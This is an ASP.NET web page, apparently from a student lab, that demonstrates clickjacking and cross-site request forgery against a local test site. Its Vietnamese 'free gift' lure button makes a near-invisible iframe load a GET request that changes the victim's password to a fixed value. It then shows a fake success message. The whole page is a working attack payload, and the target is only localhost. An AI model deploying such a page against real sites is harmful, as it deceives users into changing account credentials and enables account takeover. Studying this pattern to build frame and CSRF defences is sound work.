<%@ Page Language="C#" AutoEventWireup="true" CodeBehind="Clickjacking_GET.aspx.cs" Inherits="Website_Thongtincaythuocnam.Acctack.Clickjacking_GET" %>

<!DOCTYPE html>
<html>
<head>
  <title>Nhận quà miễn phí</title>
  <style>
    body {
      text-align: center;
      padding-top: 100px;
      background-color: #f4fff4;
    }

    h1 {
      color: green;
    }

    #fakeButton {
      padding: 15px 30px;
      font-size: 20px;
      background-color: #28a745;
      color: white;
      border: none;
      border-radius: 8px;
      cursor: pointer;
      position: relative;
      z-index: 9999;
    }

    #victimFrame {
      position: absolute;
      top: 200px;
      left: 50%;
      transform: translateX(-50%);
      opacity: 0.01;
      z-index: 1;
      width: 300px;
      height: 60px;
      border: none;
      pointer-events: auto;
    }
  </style>
</head>
<body>

  <h1>🎁 Nhận phần quà đặc biệt!</h1>
  <p>Chỉ cần click vào nút bên dưới để xác nhận</p>

  <!-- Nút giả -->
  <button id="fakeButton">Nhận quà</button>

  <!-- iframe rỗng -->
  <iframe id="victimFrame"></iframe>
<script>
    document.getElementById("fakeButton").addEventListener("click", function () {
        var iframe = document.getElementById("victimFrame");

        try {
            iframe.src = "http://localhost:51219/EditPassword.aspx?txtpassword=trung&txtconfirmPassword=trung&btnEditPassword=Xác+nhận";

            // Sau một chút thời gian, kiểm tra xem iframe có bị chặn không
            setTimeout(function () {
                try {
                    var test = iframe.contentWindow.location.href;
                    alert("Bạn đã nhận quà thành công! 🎁");
                } catch (e) {
                    alert("Trình duyệt đã chặn nội dung iframe (Clickjacking bị chặn).");
                }
            }); 
        } catch (e) {
            alert("Trình duyệt đã chặn.");
        }
    });
</script>


</body>
</html>
